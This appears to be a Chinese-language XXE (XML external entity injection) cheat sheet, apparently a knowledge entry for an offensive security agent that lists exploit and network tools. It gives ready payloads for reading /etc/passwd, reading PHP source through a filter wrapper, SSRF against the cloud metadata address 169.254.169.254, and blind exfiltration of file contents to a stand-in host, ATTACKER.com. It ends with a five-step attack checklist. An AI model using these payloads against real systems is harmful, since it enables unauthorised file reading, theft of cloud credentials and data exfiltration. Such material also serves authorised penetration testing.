---
tags: web,xxe,xml,external entity
tools: exploit_templates, network_tool
---

# XXE XML 外部实体注入

XXE 读文件: <?xml version='1.0'?><!DOCTYPE foo [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]><root>&xxe;</root>. PHP wrapper: php://filter/convert.base64-encode/resource=file.php. SSRF via XXE: <!ENTITY xxe SYSTEM 'http://169.254.169.254/latest/meta-data/'>. Blind XXE 外带: <!ENTITY xxe SYSTEM 'http://ATTACKER.com/?data=%file;'> (需 DTD 文件). XXE 利用条件: XML 解析器未禁用外部实体, libxml2.9 以下默认开启. 检测: 修改 Content-Type 为 application/xml 或 SOAP 请求.

## Checklist

1. 检测 XML 接收端点; 2. 测试 file:// 读文件; 3. SSRF 探测内网; 4. Blind XXE 外带数据; 5. PHP wrapper 读源码